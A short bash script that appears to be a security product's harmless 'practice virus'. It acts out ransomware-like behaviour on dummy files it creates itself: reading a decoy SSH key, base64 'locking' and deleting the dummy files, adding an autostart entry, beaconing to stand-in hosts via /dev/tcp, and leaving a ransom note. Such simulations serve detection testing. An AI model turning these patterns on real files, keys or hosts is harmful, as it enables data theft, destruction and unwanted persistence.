#!/bin/bash
# The Cys practice virus. It only pretends: everything it touches is its own.
# It does what real ones do, so you can see what a report looks like.
home=${HOME:-/tmp}
cat "$home/.ssh/id_rsa_old" > /dev/null 2>&1  # a fake key that Cys puts there
mkdir -p "$home/PracticeVirus" "$home/.config/autostart"
for i in 1 2 3 4 5 6; do echo "holiday photo $i" > "$home/PracticeVirus/photo$i.txt"; done
for i in 1 2 3 4 5 6; do
	base64 "$home/PracticeVirus/photo$i.txt" > "$home/PracticeVirus/photo$i.txt.locked"
	rm "$home/PracticeVirus/photo$i.txt"
done
printf '[Desktop Entry]\nType=Application\nName=Practice virus\nExec=/bin/true\n' \
	> "$home/.config/autostart/practice-virus.desktop"
timeout 3 bash -c 'echo hello > /dev/tcp/practice-virus.example/443' 2> /dev/null
timeout 3 bash -c 'echo hello > /dev/tcp/203.0.113.66/8080' 2> /dev/null
echo "Your files are locked! (Only pretending.)" > "$home/PracticeVirus/READ_ME.txt"
